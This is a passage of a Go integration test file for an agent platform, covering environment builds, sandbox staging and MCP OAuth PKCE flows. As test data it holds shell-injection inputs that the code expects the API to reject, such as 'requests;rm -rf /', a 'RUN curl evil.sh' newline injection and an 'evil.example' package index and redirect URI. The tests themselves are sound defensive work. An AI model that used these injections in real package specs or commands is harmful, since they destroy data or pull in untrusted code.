package integration_test

import (
	"context"
	"database/sql"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/MiniMax-AI/OpenAgentCore/internal/api"
	"github.com/MiniMax-AI/OpenAgentCore/internal/contracts"
	"github.com/MiniMax-AI/OpenAgentCore/internal/dispatcher"
	"github.com/MiniMax-AI/OpenAgentCore/internal/policy"
	"github.com/MiniMax-AI/OpenAgentCore/internal/sandbox"
	"github.com/MiniMax-AI/OpenAgentCore/internal/store"
)


func TestG8GapClosureEnvironmentBuildsAndDispatcherStaging(t *testing.T) {
	ctx := context.Background()
	st := newTestStack(t, nil)

	artDir := t.TempDir()
	var execCalls atomic.Int32
	builder := &store.DefaultLocalTemplateBuilder{
		ProviderName: "fake",
		ArtifactDir:  artDir,
		StepExecutor: func(_ context.Context, _ string, stepName, command string) (string, error) {
			execCalls.Add(1)
			if strings.Contains(command, "fail-this-step") {
				return "step failed on stderr", fmt.Errorf("exit status 1")
			}
			return "executed " + stepName, nil
		},
	}
	st.envBuilds.Close()
	st.envBuilds = store.NewEnvironmentBuildStore(st.db, builder, st.outbox)
	defer st.envBuilds.Close()
	st.cp.EnvBuilds = st.envBuilds

	key, _, agID := seedGroupAndEnvAgent(t, st, "grp_g8_builds", "builds@example.com", "fake-model", "")

	// 1. Invalid package token (shell injection) rejected synchronously at API validation (400),
	// and failing StepExecutor transitions build to status='error' without promoting active_build_id.
	injCode, _, _, injRaw := httpJSON(t, "POST", st.srv.URL+"/v1/environments", key, nil, map[string]any{
		"name": "inj-pkg-env",
		"config": map[string]any{
			"type":     "cloud",
			"packages": map[string]any{"pip": []string{"requests;rm -rf /"}},
		},
	})
	if injCode != 400 {
		t.Fatalf("expected 400 on shell-injection package name, got %d: %s", injCode, injRaw)
	}
	flagCode, _, _, flagRaw := httpJSON(t, "POST", st.srv.URL+"/v1/environments", key, nil, map[string]any{
		"name": "flag-pkg-env",
		"config": map[string]any{
			"type":     "cloud",
			"packages": map[string]any{"pip": []string{"--extra-index-url=https://evil.example/simple"}},
		},
	})
	if flagCode != 400 {
		t.Fatalf("expected 400 on leading-dash CLI flag package token, got %d: %s", flagCode, flagRaw)
	}
	nlStepCode, _, nlObj, nlStepRaw := httpJSON(t, "POST", st.srv.URL+"/v1/environments", key, nil, map[string]any{
		"name": "nl-step-env",
		"config": map[string]any{
			"type": "cloud",
			"steps": []map[string]any{
				{"type": "USER", "args": []string{"root\nRUN curl evil.sh"}},
			},
		},
	})
	if nlStepCode != 200 || nlObj["id"] == nil || nlObj["latest_build_id"] == nil {
		t.Fatalf("expected async build creation for nl-step-env, got %d: %s", nlStepCode, nlStepRaw)
	}
	nlEnvRec := waitEnvBuildStatus(t, st, key, nlObj["id"].(string), nlObj["latest_build_id"].(string), "error")
	if nlEnvRec["active_build_id"] != nil && nlEnvRec["active_build_id"] != "" {
		t.Fatalf("newline-rejected build must not promote active_build_id, got %v", nlEnvRec["active_build_id"])
	}
	eCode, _, eObj, eRaw := httpJSON(t, "POST", st.srv.URL+"/v1/environments", key, nil, map[string]any{
		"name": "bad-step-env",
		"config": map[string]any{
			"type": "cloud",
			"steps": []map[string]any{
				{"type": "RUN", "args": []string{"fail-this-step"}},
			},
		},
	})
	if eCode != 200 || eObj["id"] == nil {
		t.Fatalf("create bad-step env failed: %d %s", eCode, eRaw)
	}
	badEnvID := eObj["id"].(string)
	badBuildID, _ := eObj["latest_build_id"].(string)
	if badBuildID == "" {
		t.Fatalf("expected latest_build_id auto-created, got %v", eObj)
	}
	badRec := waitEnvBuildStatus(t, st, key, badEnvID, badBuildID, "error")
	if badRec["active_build_id"] != nil && badRec["active_build_id"] != "" {
		t.Fatalf("failed build must not promote active_build_id, got %v", badRec["active_build_id"])
	}

	// 2. Valid build with packages + ENV + WORKDIR + RUN materializes layer artifacts and hits cache on repeat.
	validEnvCode, _, validEnv, validRaw := httpJSON(t, "POST", st.srv.URL+"/v1/environments", key, nil, map[string]any{
		"name": "real-build-env",
		"config": map[string]any{
			"type": "cloud",
			"packages": map[string]any{
				"apt": []string{"curl"},
				"pip": []string{"numpy==1.26.4"},
				"npm": []string{"typescript@5.4.5"},
			},
			"steps": []map[string]any{
				{"type": "ENV", "args": []string{"APP_MODE=production"}},
				{"type": "WORKDIR", "args": []string{"/workspace/app"}},
				{"type": "RUN", "args": []string{"echo layer-ok"}},
			},
		},
	})
	if validEnvCode != 200 {
		t.Fatalf("create valid build env: %d %s", validEnvCode, validRaw)
	}
	envID := validEnv["id"].(string)
	b1ID := validEnv["latest_build_id"].(string)
	envAfter1 := waitEnvBuildStatus(t, st, key, envID, b1ID, "ready")
	if envAfter1["active_build_id"] != b1ID {
		t.Fatalf("expected active_build_id promoted to %s, got %v", b1ID, envAfter1["active_build_id"])
	}
	callsAfterFirst := execCalls.Load()
	if callsAfterFirst == 0 {
		t.Fatalf("expected StepExecutor to execute package/RUN steps on first build")
	}

	// Inspect materialized layerDir + add a custom file into layerDir/rootfs/ to verify Dispatcher stages it.
	_, _, b1Obj, b1Raw := httpJSON(t, "GET", st.srv.URL+"/v1/environments/"+envID+"/builds/"+b1ID, key, nil, nil)
	refMap, _ := b1Obj["provider_ref"].(map[string]any)
	layerDir, _ := refMap["layer_dir"].(string)
	if layerDir == "" {
		t.Fatalf("expected non-empty layer_dir in provider_ref: %s", b1Raw)
	}
	for _, fname := range []string{"manifest.json", "provision.sh", "env.sh"} {
		if _, statErr := os.Stat(filepath.Join(layerDir, fname)); statErr != nil {
			t.Fatalf("expected layer artifact %s: %v", fname, statErr)
		}
	}
	customRootFile := filepath.Join(layerDir, "rootfs", "opt", "custom", "hello.txt")
	if err := os.MkdirAll(filepath.Dir(customRootFile), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(customRootFile, []byte("from-env-layer"), 0o644); err != nil {
		t.Fatal(err)
	}

	// Trigger identical build without Force -> must hit cache cleanly and NOT increment execCalls.
	b2Code, _, b2Obj, b2Raw := httpJSON(t, "POST", st.srv.URL+"/v1/environments/"+envID+"/builds", key, nil, map[string]any{
		"packages": map[string]any{
			"apt": []string{"curl"},
			"pip": []string{"numpy==1.26.4"},
			"npm": []string{"typescript@5.4.5"},
		},
		"steps": []map[string]any{
			{"type": "ENV", "args": []string{"APP_MODE=production"}},
			{"type": "WORKDIR", "args": []string{"/workspace/app"}},
			{"type": "RUN", "args": []string{"echo layer-ok"}},
		},
	})
	if b2Code != 200 {
		t.Fatalf("create b2 build failed: %d %s", b2Code, b2Raw)
	}
	b2ID := b2Obj["id"].(string)
	_ = waitEnvBuildStatus(t, st, key, envID, b2ID, "ready")
	if execCalls.Load() != callsAfterFirst {
		t.Fatalf("expected cache hit on identical spec (calls %d -> %d)", callsAfterFirst, execCalls.Load())
	}

	// 3. Dispatcher pre-create template_not_ready gate + ready layer staging via FakeSandboxProvider.
	fp, err := sandbox.NewFakeSandboxProvider(sandbox.FakeSandboxOptions{
		CustomExecStream: func(context.Context, sandbox.ListedSandbox, contracts.ExecStreamSpec, io.Writer, io.Writer) (contracts.ExecHandle, error) {
			return dummyHandle{}, nil
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer fp.Close()

	workSecret := []byte("0123456789abcdef0123456789abcdef")
	wq := store.NewWorkQueue(st.db, st.es, st.sl, st.bell, store.WorkQueueOptions{WorkSecret: workSecret})
	workerHTTP := httptest.NewServer(api.NewWorkerRPCServer(st.db, st.es, st.sl, st.bell, wq, workSecret))
	defer workerHTTP.Close()

	dispTable := dispatcher.NewSandboxTable(st.db, nil)
	disp := dispatcher.New(dispatcher.Config{
		WorkerRPCURL:       workerHTTP.URL,
		HandoffWaitMs:      5000,
		ReclaimOlderThanMs: 5000,
	}, wq, fp, dispTable)
	dispCtx, dispCancel := context.WithCancel(ctx)
	dispDone := make(chan struct{})
	go func() {
		defer close(dispDone)
		_ = disp.Start(dispCtx)
	}()
	defer func() {
		dispCancel()
		<-dispDone
	}()

	// 3a. Non-ready build must fail with state_detail = 'template_not_ready' and ZERO Provider.Create calls.
	_, _, unreadySess, _ := httpJSON(t, "POST", st.srv.URL+"/v1/sessions", key, nil, map[string]any{
		"agent": agID, "environment_id": badEnvID,
	})
	unreadySessID := unreadySess["id"].(string)
	_, _ = st.db.Exec(`UPDATE session_metadata SET environment_build_id = ? WHERE session_id = ?`, badBuildID, unreadySessID)
	headBad := st.sl.Bind(contracts.ThreadRef{SessionID: unreadySessID, ThreadID: contracts.MainThreadID}, nil)
	if _, err := headBad.RequestTool(ctx, contracts.NewEvent{
		Type: "agent.tool_use",
		Body: contracts.RawJSON(`{"tool_use_id":"tu_unready","name":"bash","tool_name":"bash","input":{"command":"id"},"evaluated_permission":"allow","dispatch":{"kind":"sandbox"}}`),
	}); err != nil {
		t.Fatal(err)
	}
	waitSBDeadline := time.Now().Add(5 * time.Second)
	gotState, gotDetail := "", ""
	for time.Now().Before(waitSBDeadline) {
		qErr := st.db.QueryRow(`SELECT state, state_detail FROM sandboxes WHERE session_id = ? ORDER BY updated_at DESC LIMIT 1`, unreadySessID).Scan(&gotState, &gotDetail)
		if qErr != nil && !errors.Is(qErr, sql.ErrNoRows) {
			t.Fatal(qErr)
		}
		if gotState == "failed" && gotDetail == "template_not_ready" {
			break
		}
		time.Sleep(35 * time.Millisecond)
	}
	if gotState != "failed" || gotDetail != "template_not_ready" {
		t.Fatalf("expected dispatcher failed/template_not_ready for error build, got state=%q detail=%q", gotState, gotDetail)
	}
	if len(fp.CreateHistory()) != 0 {
		t.Fatalf("expected 0 provider.Create calls when template_not_ready, got %d", len(fp.CreateHistory()))
	}
	var badWorkState string
	if wErr := st.db.QueryRow(`SELECT state FROM work WHERE session_id = ?`, unreadySessID).Scan(&badWorkState); wErr != nil || badWorkState != "stopped" {
		t.Fatalf("expected work row stopped after template_not_ready (no reclaim loop), got state=%q err=%v", badWorkState, wErr)
	}
	// Missing/non-existent build ID must also fail template_not_ready and stop work immediately.
	_, _, missSess, _ := httpJSON(t, "POST", st.srv.URL+"/v1/sessions", key, nil, map[string]any{
		"agent": agID, "environment_id": badEnvID,
	})
	missSessID := missSess["id"].(string)
	_, _ = st.db.Exec(`UPDATE session_metadata SET environment_build_id = ? WHERE session_id = ?`, "envb_missing_999", missSessID)
	headMiss := st.sl.Bind(contracts.ThreadRef{SessionID: missSessID, ThreadID: contracts.MainThreadID}, nil)
	if _, err := headMiss.RequestTool(ctx, contracts.NewEvent{
		Type: "agent.tool_use",
		Body: contracts.RawJSON(`{"tool_use_id":"tu_miss","name":"bash","tool_name":"bash","input":{"command":"id"},"evaluated_permission":"allow","dispatch":{"kind":"sandbox"}}`),
	}); err != nil {
		t.Fatal(err)
	}
	waitMiss := time.Now().Add(5 * time.Second)
	missState, missDetail, missWorkState := "", "", ""
	for time.Now().Before(waitMiss) {
		_ = st.db.QueryRow(`SELECT state, state_detail FROM sandboxes WHERE session_id = ? ORDER BY updated_at DESC LIMIT 1`, missSessID).Scan(&missState, &missDetail)
		_ = st.db.QueryRow(`SELECT state FROM work WHERE session_id = ?`, missSessID).Scan(&missWorkState)
		if missState == "failed" && missDetail == "template_not_ready" && missWorkState == "stopped" {
			break
		}
		time.Sleep(35 * time.Millisecond)
	}
	if missState != "failed" || missDetail != "template_not_ready" || missWorkState != "stopped" {
		t.Fatalf("expected missing build ID failed/template_not_ready + stopped work, got sb=%q/%q work=%q", missState, missDetail, missWorkState)
	}

	// 3b. Ready build must call Provider.Create with oac.env_build_id/digest labels + staged manifest/provision/env/custom rootfs files.
	_, _, readySess, _ := httpJSON(t, "POST", st.srv.URL+"/v1/sessions", key, nil, map[string]any{
		"agent": agID, "environment_id": envID,
	})
	readySessID := readySess["id"].(string)
	headReady := st.sl.Bind(contracts.ThreadRef{SessionID: readySessID, ThreadID: contracts.MainThreadID}, nil)
	if _, err := headReady.RequestTool(ctx, contracts.NewEvent{
		Type: "agent.tool_use",
		Body: contracts.RawJSON(`{"tool_use_id":"tu_ready","name":"bash","tool_name":"bash","input":{"command":"echo hi"},"evaluated_permission":"allow","dispatch":{"kind":"sandbox"}}`),
	}); err != nil {
		t.Fatal(err)
	}
	createDeadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(createDeadline) {
		if len(fp.CreateHistory()) > 0 {
			break
		}
		time.Sleep(35 * time.Millisecond)
	}
	hist := fp.CreateHistory()
	if len(hist) == 0 {
		t.Fatalf("expected Dispatcher to call provider.Create for ready build")
	}
	if hist[0].Labels["oac.env_build_id"] != b2ID || hist[0].Labels["oac.env_build_digest"] == "" {
		t.Fatalf("expected env_build labels on sandbox, got %+v", hist[0].Labels)
	}
	foundPaths := map[string]string{}
	for _, pt := range hist[0].Patches {
		if pt.Content != "" {
			foundPaths[pt.Path] = pt.Content
		} else if pt.Src != "" {
			foundPaths[pt.Path] = pt.Src
		}
	}
	if !strings.Contains(foundPaths["/opt/oac/env-build/manifest.json"], b2ID) {
		t.Fatalf("expected /opt/oac/env-build/manifest.json staged, got %+v", foundPaths)
	}
	if !strings.Contains(foundPaths["/opt/oac/env-build/provision.sh"], "pip install --no-cache-dir -- 'numpy==1.26.4'") {
		t.Fatalf("expected /opt/oac/env-build/provision.sh staged, got %q", foundPaths["/opt/oac/env-build/provision.sh"])
	}
	if !strings.Contains(foundPaths["/etc/profile.d/oac-env-build.sh"], "export APP_MODE='production'") {
		t.Fatalf("expected /etc/profile.d/oac-env-build.sh staged, got %q", foundPaths["/etc/profile.d/oac-env-build.sh"])
	}
	if foundPaths["/opt/custom/hello.txt"] != customRootFile {
		t.Fatalf("expected custom rootfs file /opt/custom/hello.txt staged, got %q", foundPaths["/opt/custom/hello.txt"])
	}
}

func waitEnvBuildStatus(t *testing.T, st *testStack, key, envID, buildID, wantStatus string) map[string]any {
	t.Helper()
	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		_, _, bObj, _ := httpJSON(t, "GET", st.srv.URL+"/v1/environments/"+envID+"/builds/"+buildID, key, nil, nil)
		if bObj["status"] == wantStatus {
			_, _, eObj, _ := httpJSON(t, "GET", st.srv.URL+"/v1/environments/"+envID, key, nil, nil)
			return eObj
		}
		time.Sleep(35 * time.Millisecond)
	}
	_, _, bObj, bRaw := httpJSON(t, "GET", st.srv.URL+"/v1/environments/"+envID+"/builds/"+buildID, key, nil, nil)
	t.Fatalf("timed out waiting build %s status=%s (got %v: %s)", buildID, wantStatus, bObj["status"], bRaw)
	return nil
}

func TestG8GapClosureMCPOAuthPKCECallbackAndDualTrackRefresh(t *testing.T) {
	ctx := context.Background()
	nowMs := time.Now().UnixMilli()
	clock := &atomic.Int64{}
	clock.Store(nowMs)

	st := newTestStack(t, nil)
	vs, err := store.NewVaultStore(st.db, []byte("0123456789abcdef0123456789abcdef"), clock.Load)
	if err != nil {
		t.Fatal(err)
	}
	defer vs.Close()
	st.cp.Vaults = vs
	st.sessions.SetVaultStore(vs)

	// Mock OAuth AS supporting RFC 9728 protected-resource -> RFC 8414 metadata + PKCE S256 token + refresh.
	var mu sync.Mutex
	var lastCodeChallenge string
	var refreshCount atomic.Int32
	var forcePermanentRefreshFail atomic.Bool
	var oauthBase string

	oauthSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/.well-known/oauth-protected-resource":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"authorization_servers": []string{oauthBase + "/authz"},
			})
		case "/.well-known/oauth-authorization-server/authz", "/authz/.well-known/oauth-authorization-server":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"issuer":                 oauthBase,
				"authorization_endpoint": oauthBase + "/authorize",
				"token_endpoint":         oauthBase + "/token",
			})
		case "/token":
			_ = r.ParseForm()
			gt := r.FormValue("grant_type")
			if gt == "authorization_code" {
				verifier := r.FormValue("code_verifier")
				sum := sha256.Sum256([]byte(verifier))
				gotChallenge := base64.RawURLEncoding.EncodeToString(sum[:])
				mu.Lock()
				wantChallenge := lastCodeChallenge
				mu.Unlock()
				if gotChallenge != wantChallenge {
					w.WriteHeader(http.StatusBadRequest)
					_ = json.NewEncoder(w).Encode(map[string]any{"error": "invalid_grant", "error_description": "pkce mismatch"})
					return
				}
				cid := r.FormValue("client_id")
				sec := r.FormValue("client_secret")
				if cid == "cid_other_unregistered" {
					if sec != "" {
						w.WriteHeader(http.StatusUnauthorized)
						_ = json.NewEncoder(w).Encode(map[string]any{"error": "unexpected_leaked_secret"})
						return
					}
				} else if sec != "cli-secret-xyz" {
					w.WriteHeader(http.StatusUnauthorized)
					return
				}
				_ = json.NewEncoder(w).Encode(map[string]any{
					"access_token":  "tok_initial_111",
					"refresh_token": "ref_tok_111",
					"expires_in":    120,
					"scope":         "mcp:tools",
				})
				return
			}
			if gt == "refresh_token" {
				if forcePermanentRefreshFail.Load() {
					w.WriteHeader(http.StatusBadRequest)
					_ = json.NewEncoder(w).Encode(map[string]any{"error": "invalid_grant"})
					return
				}
				n := refreshCount.Add(1)
				time.Sleep(40 * time.Millisecond)
				_ = json.NewEncoder(w).Encode(map[string]any{
					"access_token":  fmt.Sprintf("tok_refreshed_%d", n),
					"refresh_token": fmt.Sprintf("ref_tok_%d", n+100),
					"expires_in":    300,
				})
				return
			}
			w.WriteHeader(http.StatusBadRequest)
		default:
			w.WriteHeader(http.StatusNotFound)
		}
	}))
	defer oauthSrv.Close()
	oauthBase = oauthSrv.URL

	key, _, _ := seedGroupAndEnvAgent(t, st, "grp_oauth", "oauth@example.com", "fake-model", "")

	// 1. SSRF protection rejects 127.0.0.1 discovery when AllowPrivateIPs = false.
	vCode, _, vObj, vRaw := httpJSON(t, "POST", st.srv.URL+"/v1/vaults", key, nil, map[string]any{"display_name": "oauth-vault"})
	if vCode != 200 {
		t.Fatalf("create vault: %d %s", vCode, vRaw)
	}
	vaultID := vObj["id"].(string)

	vs.SetOAuthConfig(store.OAuthConfig{AllowPrivateIPs: false})
	ssrfCode, _, _, ssrfRaw := httpJSON(t, "POST", st.srv.URL+"/v1/vaults/"+vaultID+"/credentials:connect", key, nil, map[string]any{
		"mcp_server_url": oauthBase + "/mcp",
		"client_id":      "cid_1",
		"redirect_uri":   "https://app.example.com/callback",
	})
	if ssrfCode != 400 {
		t.Fatalf("expected SSRF 400 with AllowPrivateIPs=false, got %d: %s", ssrfCode, ssrfRaw)
	}

	// Enable loopback for local mock + configure redirect allowlist.
	vs.SetOAuthConfig(store.OAuthConfig{
		AllowPrivateIPs:   true,
		RedirectAllowlist: []string{st.srv.URL + "/v1/oauth/callback"},
	})

	// 2. Register static OAuth client with DEK-sealed client_secret.
	regCode, _, regObj, regRaw := httpJSON(t, "POST", st.srv.URL+"/v1/vaults/"+vaultID+"/oauth/clients", key, nil, map[string]any{
		"server_origin": oauthBase,
		"client_id":     "cid_static_1",
		"client_secret": "cli-secret-xyz",
		"redirect_uri":  st.srv.URL + "/v1/oauth/callback",
	})
	if regCode != 200 || regObj["has_secret"] != true || strings.Contains(regRaw, "cli-secret-xyz") {
		t.Fatalf("register oauth client failed/leaked %d: %s", regCode, regRaw)
	}
	globalCode, _, _, _ := httpJSON(t, "POST", st.srv.URL+"/v1/vaults/"+vaultID+"/oauth/clients", key, nil, map[string]any{
		"server_origin": oauthBase,
		"client_id":     "cid_global",
		"global":        true,
	})
	if globalCode != 403 {
		t.Fatalf("expected 403 when tenant API sets global=true on oauth client reg, got %d", globalCode)
	}
	// Secondary client registration for CRUD + mismatched client_id secret isolation check.
	reg2Code, _, reg2Obj, _ := httpJSON(t, "POST", st.srv.URL+"/v1/vaults/"+vaultID+"/oauth/clients", key, nil, map[string]any{
		"server_origin": "https://other-mcp.example.com",
		"client_id":     "cid_temp_del",
		"client_secret": "temp-sec",
	})
	if reg2Code != 200 {
		t.Fatalf("expected temp reg create 200, got %d", reg2Code)
	}
	listRegCode, _, listRegObj, _ := httpJSON(t, "GET", st.srv.URL+"/v1/vaults/"+vaultID+"/oauth/clients", key, nil, nil)
	if listRegCode != 200 || len(listRegObj["data"].([]any)) != 2 {
		t.Fatalf("expected 2 oauth client registrations, got %d (%v)", listRegCode, listRegObj)
	}
	reg2ID := reg2Obj["id"].(string)
	delRegCode, _, _ := httpMethodRaw(t, "DELETE", st.srv.URL+"/v1/vaults/"+vaultID+"/oauth/clients/"+reg2ID, key, nil, nil)
	if delRegCode != 200 {
		t.Fatalf("expected 200 deleting oauth client reg, got %d", delRegCode)
	}
	delMissingCode, _, _ := httpMethodRaw(t, "DELETE", st.srv.URL+"/v1/vaults/"+vaultID+"/oauth/clients/"+reg2ID, key, nil, nil)
	if delMissingCode != 404 {
		t.Fatalf("expected 404 deleting missing oauth client reg, got %d", delMissingCode)
	}
	errCbCode, _, _ := httpMethodRaw(t, "GET", st.srv.URL+"/v1/oauth/callback?error=access_denied&error_description=nope", "", nil, nil)
	if errCbCode != 400 {
		t.Fatalf("expected 400 on GET /v1/oauth/callback?error=access_denied, got %d", errCbCode)
	}
	// Reject unlisted redirect_uri.
	badRedirCode, _, _, _ := httpJSON(t, "POST", st.srv.URL+"/v1/vaults/"+vaultID+"/credentials/oauth/connect", key, nil, map[string]any{
		"mcp_server_url": oauthBase + "/mcp",
		"redirect_uri":   "https://evil.example.com/steal",
	})
	if badRedirCode != 400 {
		t.Fatalf("expected 400 on unallowlisted redirect_uri, got %d", badRedirCode)
	}

	// 3. Start OAuth connect (RFC 9728 -> RFC 8414 discovery + PKCE S256 + sealed verifier).
	connCode, _, connObj, connRaw := httpJSON(t, "POST", st.srv.URL+"/v1/vaults/"+vaultID+"/credentials:connect", key, nil, map[string]any{
		"mcp_server_url": oauthBase + "/mcp",
		"display_name":   "Mock MCP OAuth",
		"scopes":         "mcp:tools",
	})
	if connCode != 200 {
		t.Fatalf("connect failed %d: %s", connCode, connRaw)
	}
	authURLStr := connObj["authorization_url"].(string)
	parsedAuthU, _ := url.Parse(authURLStr)
	stateParam := parsedAuthU.Query().Get("state")
	challengeParam := parsedAuthU.Query().Get("code_challenge")
	if stateParam == "" || challengeParam == "" || parsedAuthU.Query().Get("code_challenge_method") != "S256" {
		t.Fatalf("unexpected authorization_url params: %s", authURLStr)
	}
	mu.Lock()
	lastCodeChallenge = challengeParam
	mu.Unlock()

	// 4. Complete pre-auth /v1/oauth/callback -> atomically consumes state & persists DEK-sealed credential.
	cbCode, cbObj, cbRaw := httpMethodRaw(t, "GET", st.srv.URL+"/v1/oauth/callback?state="+url.QueryEscape(stateParam)+"&code=auth_code_1", "", nil, nil)
	if cbCode != 200 || strings.Contains(cbRaw, "tok_initial_111") || strings.Contains(cbRaw, "ref_tok_111") {
		t.Fatalf("oauth callback failed or leaked token %d: %s", cbCode, cbRaw)
	}
	credID := cbObj["credential"].(map[string]any)["id"].(string)

	// Replaying the same state must fail atomically (single-use state).
	replayCode, _, _ := httpMethodRaw(t, "GET", st.srv.URL+"/v1/oauth/callback?state="+url.QueryEscape(stateParam)+"&code=auth_code_1", "", nil, nil)
	if replayCode != 400 {
		t.Fatalf("expected 400 replaying consumed OAuth state, got %d", replayCode)
	}

	// Resolve returns initial token without refresh while >60s remains.
	hdrs1, err := vs.ResolveMCPHeaders(ctx, "grp_oauth", []string{vaultID}, oauthBase+"/mcp")
	if err != nil || hdrs1["Authorization"] != "Bearer tok_initial_111" {
		t.Fatalf("expected initial token, got %v err=%v", hdrs1, err)
	}

	// 5. Advance clock into 60s skew window -> concurrent ResolveMCPHeaders triggers single lazy refresh (DB lease stampede guard).
	clock.Add(75 * 1000) // 45s left (<60s skew)
	var wg sync.WaitGroup
	results := make([]string, 4)
	for i := 0; i < 4; i++ {
		wg.Add(1)
		go func(idx int) {
			defer wg.Done()
			h, rErr := vs.ResolveMCPHeaders(ctx, "grp_oauth", []string{vaultID}, oauthBase+"/mcp")
			if rErr == nil && h != nil {
				results[idx] = h["Authorization"]
			}
		}(i)
	}
	wg.Wait()
	if refreshCount.Load() != 1 {
		t.Fatalf("expected concurrent refresh stampede guard to run 1 refresh, got %d", refreshCount.Load())
	}
	for i, got := range results {
		if got != "Bearer tok_refreshed_1" {
			t.Fatalf("goroutine %d expected Bearer tok_refreshed_1, got %q", i, got)
		}
	}

	// 6. Advance clock into 5-minute background window -> RefreshDueMCPOAuthCredentials refreshes proactively.
	clock.Add(270 * 1000) // <5m remaining before 300s expiry
	refreshed, err := vs.RefreshDueMCPOAuthCredentials(ctx)
	if err != nil || refreshed != 1 || refreshCount.Load() != 2 {
		t.Fatalf("expected background refresh count 1 (total 2), got refreshed=%d total=%d err=%v", refreshed, refreshCount.Load(), err)
	}

	// 7. Permanent invalid_grant marks needs_reauth=true without crashing ResolveMCPHeaders (returns nil).
	forcePermanentRefreshFail.Store(true)
	failStatus1, _, failRefreshRaw := httpMethodRaw(t, "POST", st.srv.URL+"/v1/vaults/"+vaultID+"/credentials/"+credID+"/refresh", key, nil, []byte(`{}`))
	if failStatus1 != 400 {
		t.Fatalf("expected 400 on invalid_grant refresh, got %d: %s", failStatus1, failRefreshRaw)
	}
	_, _, gotCredObj, gotCredRaw := httpJSON(t, "GET", st.srv.URL+"/v1/vaults/"+vaultID+"/credentials/"+credID, key, nil, nil)
	if gotCredObj["auth"].(map[string]any)["needs_reauth"] != true {
		t.Fatalf("expected needs_reauth=true after invalid_grant, got: %s", gotCredRaw)
	}
	if hAfterFail, hErr := vs.ResolveMCPHeaders(ctx, "grp_oauth", []string{vaultID}, oauthBase+"/mcp"); hErr != nil || hAfterFail != nil {
		t.Fatalf("expected ResolveMCPHeaders to return nil without crashing session when needs_reauth=true, got h=%v err=%v", hAfterFail, hErr)
	}

	// 8. Verify vault_audit and RedactSecretVariants.
	audCode, _, audObj, audRaw := httpJSON(t, "GET", st.srv.URL+"/v1/vaults/"+vaultID+"/audit", key, nil, nil)
	if audCode != 200 || len(audObj["data"].([]any)) < 4 {
		t.Fatalf("expected >=4 vault_audit records, got %d: %s", audCode, audRaw)
	}
	rawSec := "super-secret+val/1"
	dirty := "raw=" + rawSec + " b64=" + base64.StdEncoding.EncodeToString([]byte(rawSec)) + " url=" + url.QueryEscape(rawSec)
	clean := store.RedactSecretVariants(dirty, []string{rawSec})
	if strings.Contains(clean, rawSec) || strings.Contains(clean, base64.StdEncoding.EncodeToString([]byte(rawSec))) || strings.Contains(clean, url.QueryEscape(rawSec)) {
		t.Fatalf("expected all secret encoding variants redacted, got: %s", clean)
	}

	// 9. Verify POST /v1/oauth/callback form_post + JSON modes, explicit refresh 400 on needs_reauth,
	// and deleted-vault rejection at callback completion.
	_, _, connFormObj, _ := httpJSON(t, "POST", st.srv.URL+"/v1/vaults/"+vaultID+"/credentials:connect", key, nil, map[string]any{
		"mcp_server_url": oauthBase + "/mcp",
		"client_id":      "cid_other_unregistered",
	})
	formAuthU, _ := url.Parse(connFormObj["authorization_url"].(string))
	mu.Lock()
	lastCodeChallenge = formAuthU.Query().Get("code_challenge")
	mu.Unlock()
	formBody := url.Values{"state": {formAuthU.Query().Get("state")}, "code": {"auth_code_form"}}.Encode()
	fReq, _ := http.NewRequest("POST", st.srv.URL+"/v1/oauth/callback", strings.NewReader(formBody))
	fReq.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	fResp, fErr := http.DefaultClient.Do(fReq)
	if fErr != nil || fResp.StatusCode != 200 {
		t.Fatalf("expected 200 on POST /v1/oauth/callback form_post, got %v err=%v", fResp, fErr)
	}
	fResp.Body.Close()

	// Reject inline client_secret on connect with clear 400 instead of silently dropping it.
	inlineSecStatus, _, inlineSecBody := httpMethodRaw(t, "POST", st.srv.URL+"/v1/vaults/"+vaultID+"/credentials:connect", key, map[string]string{"Content-Type": "application/json"}, []byte(fmt.Sprintf(`{"mcp_server_url":%q,"client_id":"cid_inline","client_secret":"sec_inline"}`, oauthBase+"/mcp")))
	if inlineSecStatus != 400 {
		t.Fatalf("expected 400 rejecting inline client_secret on connect, got %d: %s", inlineSecStatus, inlineSecBody)
	}

	// Verify 200 OK on POST /v1/oauth/callback with Content-Type: application/json.
	_, _, connJSONObj, _ := httpJSON(t, "POST", st.srv.URL+"/v1/vaults/"+vaultID+"/credentials:connect", key, nil, map[string]any{
		"mcp_server_url": oauthBase + "/mcp",
	})
	jsonAuthU, _ := url.Parse(connJSONObj["authorization_url"].(string))
	mu.Lock()
	lastCodeChallenge = jsonAuthU.Query().Get("code_challenge")
	mu.Unlock()
	jsonCbStatus, jsonCbObj, jsonCbRaw := httpMethodRaw(t, "POST", st.srv.URL+"/v1/oauth/callback", "", map[string]string{"Content-Type": "application/json"}, []byte(fmt.Sprintf(`{"state":%q,"code":"auth_code_json"}`, jsonAuthU.Query().Get("state"))))
	if jsonCbStatus != 200 || jsonCbObj["type"] != "oauth_callback_complete" {
		t.Fatalf("expected 200 oauth_callback_complete on POST application/json callback, got %d: %s", jsonCbStatus, jsonCbRaw)
	}
	jsonCredID := jsonCbObj["credential"].(map[string]any)["id"].(string)

	// Deleted vault mid-flight: start flow in a fresh vault, delete the vault, then complete POST JSON callback -> 400 "target vault no longer exists".
	_, _, delVObj, _ := httpJSON(t, "POST", st.srv.URL+"/v1/vaults", key, nil, map[string]any{"display_name": "ephemeral-vault"})
	delVID := delVObj["id"].(string)
	_, _, connDelObj, _ := httpJSON(t, "POST", st.srv.URL+"/v1/vaults/"+delVID+"/credentials/oauth/connect", key, nil, map[string]any{
		"mcp_server_url": oauthBase + "/mcp",
	})
	delAuthU, _ := url.Parse(connDelObj["authorization_url"].(string))
	delStatus, _, _ := httpMethodRaw(t, "DELETE", st.srv.URL+"/v1/vaults/"+delVID, key, nil, nil)
